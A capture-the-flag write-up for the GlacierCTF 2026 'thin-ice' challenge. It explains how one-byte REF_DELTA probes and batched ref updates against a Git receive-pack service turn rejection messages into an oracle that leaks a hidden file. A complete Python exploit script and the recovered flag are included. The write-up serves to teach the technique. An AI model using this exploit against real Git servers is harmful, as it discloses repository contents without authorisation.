# thin-ice

**GlacierCTF 2026**

**Category:** Misc  
**Challenge:** thin-ice

### Overview

The challenge exposes a bare Git repository containing `flag.txt`, but conventional object retrieval is disabled. `git-upload-pack` and `git-upload-archive` are unavailable; only `git-receive-pack` is enabled, and an `update` hook refuses all reference updates.

I found that I did not need a successful push to recover the flag. The receive-pack service resolves Git delta bases and reports individual reference-validation results. I used `REF_DELTA` objects to copy one unknown byte from an existing object and tested the 256 possible object IDs through reference updates, turning rejected pushes into a **byte-extraction oracle**.

The recovery chain is:

```text
Git daemon with upload-pack disabled
    → discover the advertised commit through receive-pack
    → construct a one-byte REF_DELTA existence oracle
    → batch candidate refs into a single push
    → recover the commit's tree SHA-1
    → recover the tree's binary blob SHA-1
    → determine blob size (27 bytes)
    → extract all 27 bytes using lightweight tag refs
    → verify recovered bytes against the original Git blob SHA-1
    → submit the flag
```

### Repository configuration and attack surface

I started with the provided startup script, which creates a repository containing a single tracked file. These were the relevant lines:

```sh
git init --quiet --initial-branch=main "$worktree"
printf '%s' "$(cat /flag.txt)" > "$worktree/flag.txt"
git -C "$worktree" add flag.txt
git -C "$worktree" commit --quiet -m 'test.'
git clone --quiet --bare "$worktree" /srv/git/shared.git
printf '#!/bin/sh\nexit 1\n' > /srv/git/shared.git/hooks/update
```

The daemon starts with the following relevant service configuration:

```sh
git daemon --export-all \
  --enable=receive-pack \
  --disable=upload-pack \
  --disable=upload-archive \
  --port=1337 /srv/git/shared.git
```

Since `upload-pack` is disabled, neither `git clone` nor `git fetch` could retrieve the objects. I could still obtain the current `main` reference from the receive-pack advertisement:

```text
2c7c30925427d63273b2fb14c7b81c6fe4197074 refs/heads/main
```

The rejecting hook prevented reference updates, but I noticed that **the server still unpacked objects and checked whether the requested new targets existed**. That difference in rejection reasons became the side channel.

### Building a REF_DELTA oracle

A Git object is identified by a hash of its canonical representation:

```python
import hashlib

def git_oid(kind, content):
    raw = kind.encode() + b" " + str(len(content)).encode() + b"\x00" + content
    return hashlib.sha1(raw).hexdigest()
```

A `REF_DELTA` references an existing object by SHA-1 and describes how to build another object from it. I used a **single-byte copy** from a chosen offset of the remote base:

```python
delta = (
    encode_varint(base_size)
    + encode_varint(target_size)
    + insert(known_prefix)
    + bytes([0x91, offset, 0x01])
    + insert(known_suffix)
)
```

For offsets below 256, `91 <offset> 01` copies one byte from the existing object. I did not know the byte itself, but I could calculate the target SHA-1 for every possible candidate:

```text
candidate_target = known_prefix || candidate_byte || known_suffix
expected_oid     = SHA1("<type> <size>\0" || candidate_target)
```

I sent the actual byte-copy delta in the packfile and pointed each reference update at the object ID predicted for one candidate. The server distinguished the match through its reference-status report:

```text
unpack ok
ng refs/heads/probe-correct hook declined
ng refs/heads/probe-wrong missing necessary objects
```

In these probes, `hook declined` meant that the candidate object existed and processing reached the rejecting hook. `missing necessary objects` meant that the requested candidate was absent. I kept connection errors and unpack failures separate: **neither is evidence that a byte candidate is wrong**.

My early probes produced misleading matches when different checks reused the same target object ID. I fixed this by including a per-run nonce, byte position, and candidate label in the generated content. I accepted a byte only when exactly one candidate matched and every other candidate received an explicit negative response.

### Multiplexing candidate checks

At first, I tested each hexadecimal candidate with a separate push. This was expensive because the Git endpoint sometimes returned `ERR access denied or repository not exported`, even for an otherwise valid instance.

I reduced the connection cost by sending **many independent candidate-reference updates in one receive-pack request**. The server returned a separate `ng <ref> <reason>` line for each reference.

The tree SHA-1 appears in the commit as 40 ASCII hexadecimal characters, so each position had 16 candidates. I tested four positions per batch:

```text
One Git connection
    → one packfile containing 64 REF_DELTA candidates
    → 64 reference update commands
    → 64 individual status responses
    → four recovered hexadecimal characters
```

For each position in a valid batch, I required one `hook declined` response and fifteen `missing necessary objects` responses.

This recovered the tree ID:

```text
6fe60ef3d25dd3e8bccec929a4b44297e80e41a0
```

Recovering the final 23 tree-ID characters took **six packfiles and 34 Git connections**.

### Recovering the blob object ID

A Git tree entry for the file has this binary layout:

```text
100644 flag.txt\0 || 20-byte binary blob SHA-1
```

The known header is 16 bytes long, placing the unknown blob ID at tree offsets 16 through 35. Unlike the hexadecimal tree ID in the commit, each binary byte could be any value from `0x00` through `0xff`. I therefore tested **256 candidates per byte**, using the known tree object as the REF_DELTA base.

I recovered the first binary byte, `5c`, twice on separate challenge instances. I then used it as a positive control while testing two new positions per batch. The resulting blob ID was:

```text
5c5955cf03e044090e9db2f2280fe08acdb1c5e1
```

The last 13 bytes took seven packfiles, with 512 or 768 individual reference responses each. By Phase 24, I had reconstructed all 20 bytes.

### Discovering the blob length

Before copying bytes from the blob, the delta header must declare the exact base-object size. A REF_DELTA that declares the wrong `base_size` fails during unpacking.

I checked this behavior locally: a 20-byte test blob accepted a delta declaring 20 bytes and rejected one declaring 21. My first remote probes tested sizes 40–67 without finding a match. I then included a known-size, 36-byte tree as a positive control for later tests.

The size-recovery checkpoint gave:

```text
BLOB_SIZE: 27
```

I later checked that length by hashing the recovered 27 bytes as a Git blob and comparing the result with the extracted object ID.

### Extracting the flag with lightweight tag references

For the final extraction, I removed the need for helper commits and trees. The receive-pack service also validated `refs/tags/...` targets pointing directly to blob objects. Each batch contained:

```text
4 REF_DELTA objects:
    1 known-positive control
    3 one-byte copy probes

770 reference updates:
    1 positive control
    1 deliberately absent negative control
    3 × 256 candidate tag refs
```

The packfiles were only about **336–344 bytes**. I sent the candidate OIDs as reference-update commands instead of transmitting 768 separate objects.

I recovered the flag bytes in nine batches:

| Batch | Byte offsets | Extracted bytes |
| --- | --- | --- |
| 1 | 0–2 | `gct` |
| 2 | 3–5 | `f{p` |
| 3 | 6–8 | `4ck` |
| 4 | 9–11 | `_y0` |
| 5 | 12–14 | `ur_` |
| 6 | 15–17 | `d3l` |
| 7 | 18–20 | `t4_` |
| 8 | 21–23 | `6af` |
| 9 | 24–26 | `n7}` |

In Phase 28, I used **9 packfiles, 32 Git connections, and 6,930 checked reference responses** to recover all 27 bytes.

### Exploit flow

1. I started a challenge instance, completed its proof of work, and read the `receive-pack` advertisement.
2. I used the advertised commit as a REF_DELTA base and recovered its tree ID through 16-way hexadecimal candidate checks.
3. I used the recovered tree as the base for 256-way binary-byte checks, reconstructing the blob ID.
4. I determined the blob size, using positive controls and treating connection failures as inconclusive.
5. I constructed one-byte-copy REF_DELTA probes for the blob, grouping three positions into each packfile.
6. I mapped candidate hashes to unique `refs/tags/` names and checked every response against positive and negative controls.
7. I concatenated the recovered bytes and confirmed that their Git blob SHA-1 matched the recovered object ID.
8. I submitted the flag.

### Complete exploit

This Python script consolidates the **final byte-extraction stage**, after I had already recovered the commit ID, blob ID, and 27-byte blob size. It starts a challenge instance, solves PoW using my existing kCTF helper, checks the Git advertisement, runs nine three-byte batches, verifies the control responses, and checks the recovered blob SHA-1.

The script uses the Python standard library and my existing PoW helper at `/root/fork3/thinice/kctf_pow.py`. For reproduction, save it as `exploit.py` and run `python3 exploit.py` in the challenge environment with that helper available. It does not repeat the earlier tree-ID and blob-ID recovery phases.

```python
import hashlib
import os
import re
import socket
import struct
import subprocess
import time
import zlib
from urllib.parse import urlsplit

HOST = "challs.glacierctf.com"
HEAD = "2c7c30925427d63273b2fb14c7b81c6fe4197074"
BLOB = "5c5955cf03e044090e9db2f2280fe08acdb1c5e1"
SIZE = 27
SOLVER = "/root/fork3/thinice/kctf_pow.py"

def oid(kind, data):
    raw = kind.encode() + b" " + str(len(data)).encode() + b"\0" + data
    return hashlib.sha1(raw).hexdigest()

def varint(value):
    result = bytearray()
    while True:
        chunk = value & 127
        value >>= 7
        result.append(chunk | (128 if value else 0))
        if not value:
            return bytes(result)

def pack_header(kind, length):
    chunk = (kind << 4) | (length & 15)
    length >>= 4
    result = bytearray()
    while length:
        result.append(chunk | 128)
        chunk = length & 127
        length >>= 7
    result.append(chunk)
    return bytes(result)

def insert(data):
    result = bytearray()
    for start in range(0, len(data), 127):
        piece = data[start:start + 127]
        result.extend((len(piece),))
        result.extend(piece)
    return bytes(result)

def pkt(data):
    return f"{len(data) + 4:04x}".encode() + data

def recv_all(sock, timeout=15, advertisement=False):
    result = bytearray()
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        try:
            chunk = sock.recv(65536)
        except socket.timeout:
            if advertisement and result:
                break
            continue
        if not chunk:
            break
        result.extend(chunk)
        if advertisement and result.endswith(b"0000"):
            break
    return bytes(result)

def read_until(sock, data, pattern, timeout=30):
    deadline = time.monotonic() + timeout
    regex = re.compile(pattern, re.I | re.S)
    while time.monotonic() < deadline and not regex.search(data):
        sock.settimeout(0.5)
        try:
            chunk = sock.recv(8192)
        except socket.timeout:
            continue
        if not chunk:
            break
        data.extend(chunk)
    if not regex.search(data):
        raise RuntimeError("launcher prompt not received")

def launch():
    sock = socket.create_connection((HOST, 13372), timeout=10)
    transcript = bytearray()
    try:
        read_until(sock, transcript, rb"Solution\?\s*")
        token = re.search(rb"\bsolve\s+(s\.[^\s]+)", transcript)
        if not token:
            raise RuntimeError("PoW token missing")
        process = subprocess.run(
            ["python3", SOLVER, "solve", token.group(1).decode()],
            capture_output=True, text=True, timeout=180, check=True,
        )
        answer = process.stdout.strip().splitlines()[-1]
        if not re.fullmatch(r"s\.[A-Za-z0-9+/=]+", answer):
            raise RuntimeError("unexpected PoW response")
        sock.sendall(answer.encode() + b"\n")
        read_until(sock, transcript, rb"Press\s+\[ENTER\]\s+to start a new instance")
        sock.sendall(b"\n")
        read_until(sock, transcript, rb"Press\s+\[ENTER\]\s+to stop the instance")
        match = re.search(rb"git://[^\s\x1b]+", transcript)
        if not match:
            raise RuntimeError("Git URL missing")
        url = match.group().decode()
        parsed = urlsplit(url)
        if parsed.hostname != HOST or parsed.port != 13360:
            raise RuntimeError("unexpected challenge endpoint")
        return sock, url
    except Exception:
        sock.close()
        raise

def build(positions, nonce):
    objects = []
    updates = []
    control = b"control:" + nonce.encode() + b"\n"
    control_oid = oid("blob", control)
    delta = varint(SIZE) + varint(len(control)) + insert(control)
    objects.append(pack_header(7, len(delta)) + bytes.fromhex(BLOB) + zlib.compress(delta))
    updates.append((None, None, control_oid, f"refs/tags/{nonce}-positive"))
    absent = oid("blob", b"absent:" + nonce.encode() + b"\n")
    updates.append((None, None, absent, f"refs/tags/{nonce}-negative"))

    for position in positions:
        prefix = b"sample:" + nonce.encode() + b":" + str(position).encode() + b":"
        suffix = b"\n"
        length = len(prefix) + 1 + len(suffix)
        delta = (varint(SIZE) + varint(length) + insert(prefix)
                 + bytes([0x91, position, 1]) + insert(suffix))
        objects.append(pack_header(7, len(delta)) + bytes.fromhex(BLOB) + zlib.compress(delta))
        for candidate in range(256):
            expected = oid("blob", prefix + bytes([candidate]) + suffix)
            ref = f"refs/tags/{nonce}-p{position:02d}-{candidate:02x}"
            updates.append((position, candidate, expected, ref))

    body = b"PACK" + struct.pack(">II", 2, len(objects)) + b"".join(objects)
    pack = body + hashlib.sha1(body).digest()
    commands = bytearray()
    for index, (_, _, expected, ref) in enumerate(updates):
        command = b"0" * 40 + b" " + expected.encode() + b" " + ref.encode()
        if index == 0:
            command += b"\0report-status"
        commands.extend(pkt(command + b"\n"))
    commands.extend(b"0000")
    return bytes(commands), pack, updates

def parse_status(raw, updates, positions):
    lines = []
    offset = 0
    while offset + 4 <= len(raw):
        length = int(raw[offset:offset + 4], 16)
        offset += 4
        if length == 0:
            break
        if length < 4 or offset + length - 4 > len(raw):
            raise RuntimeError("incomplete status packet")
        lines.append(raw[offset:offset + length - 4])
        offset += length - 4
    if offset != len(raw) or not lines or lines[0] != b"unpack ok\n":
        raise RuntimeError("Git unpack or protocol failure")

    expected_refs = {ref for _, _, _, ref in updates}
    statuses = {}
    for line in lines[1:]:
        match = re.fullmatch(
            rb"ng ([^ ]+) (hook declined|missing necessary objects)\n", line
        )
        if not match:
            raise RuntimeError(f"unexpected status: {line!r}")
        ref, status = match.group(1).decode(), match.group(2).decode()
        if ref not in expected_refs or ref in statuses:
            raise RuntimeError("duplicate or unexpected reference")
        statuses[ref] = status
    if set(statuses) != expected_refs:
        raise RuntimeError("missing reference statuses")
    if statuses[updates[0][3]] != "hook declined":
        raise RuntimeError("positive control failed")
    if statuses[updates[1][3]] != "missing necessary objects":
        raise RuntimeError("negative control failed")

    result = {}
    for position in positions:
        matches = [candidate for pos, candidate, _, ref in updates
                   if pos == position and statuses[ref] == "hook declined"]
        negatives = sum(pos == position and statuses[ref] == "missing necessary objects"
                        for pos, _, _, ref in updates)
        if len(matches) != 1 or negatives != 255:
            raise RuntimeError(f"ambiguous byte at offset {position}")
        result[position] = matches[0]
    return result

def query(url, positions, max_attempts=20):
    parsed = urlsplit(url)
    nonce = "fork3-" + os.urandom(8).hex()
    commands, pack, updates = build(positions, nonce)
    for attempt in range(1, max_attempts + 1):
        sent = False
        try:
            with socket.create_connection((parsed.hostname, parsed.port), timeout=6) as sock:
                sock.settimeout(0.7)
                request = (b"git-receive-pack " + parsed.path.encode()
                           + b"\0host=" + parsed.hostname.encode()
                           + b":" + str(parsed.port).encode() + b"\0")
                sock.sendall(pkt(request))
                advertisement = recv_all(sock, timeout=5, advertisement=True)
                match = re.search(rb"([0-9a-f]{40}) refs/heads/main", advertisement)
                if not match:
                    continue
                if match.group(1).decode() != HEAD:
                    raise RuntimeError("remote commit changed")
                sent = True
                sock.sendall(commands + pack)
                sock.shutdown(socket.SHUT_WR)
                response = recv_all(sock, timeout=20)
                result = parse_status(response, updates, positions)
                print(f"batch {positions}: {result} ({len(updates)} refs)")
                return result
        except (socket.timeout, OSError):
            if sent:
                raise RuntimeError("connection lost after sending pack; result unknown")
            continue
    raise RuntimeError("no available Git receive-pack connection")

def main():
    launcher, url = launch()
    try:
        recovered = bytearray(SIZE)
        for offset in range(0, SIZE, 3):
            positions = list(range(offset, min(SIZE, offset + 3)))
            for position, value in query(url, positions).items():
                recovered[position] = value
        digest = oid("blob", bytes(recovered))
        print("Blob SHA-1:", digest)
        print("Expected:   ", BLOB)
        if digest != BLOB:
            raise RuntimeError("reconstruction failed SHA-1 verification")
        print("Flag:", recovered.decode("utf-8"))
    finally:
        try:
            launcher.sendall(b"\n")
        except OSError:
            pass
        launcher.close()

if __name__ == "__main__":
    main()
```

The run returned one positive and 255 negative results for each byte, reconstructing this 27-byte string:

```text
gctf{p4ck_y0ur_d3lt4_6afn7}
```

I verified the result against the blob identifier:

```text
Expected blob:      5c5955cf03e044090e9db2f2280fe08acdb1c5e1
Reconstructed blob: 5c5955cf03e044090e9db2f2280fe08acdb1c5e1
SHA1_MATCH: True
```

I used resumable phase scripts and checkpoints during the investigation. The self-contained script above brings the final extraction stage together in one place.

### Flag

```text
gctf{p4ck_y0ur_d3lt4_6afn7}
```

### Takeaway

Thin-Ice showed me that blocking object downloads and rejecting pushes does not necessarily prevent data exposure. `receive-pack` still resolved delta bases and disclosed whether candidate objects existed through distinct reference-status errors. The one-byte `REF_DELTA` copy provided the oracle, while batched reference updates made it practical. Unique probe IDs, positive and negative controls, strict response handling, and the final Git SHA-1 comparison kept the byte recovery reliable.
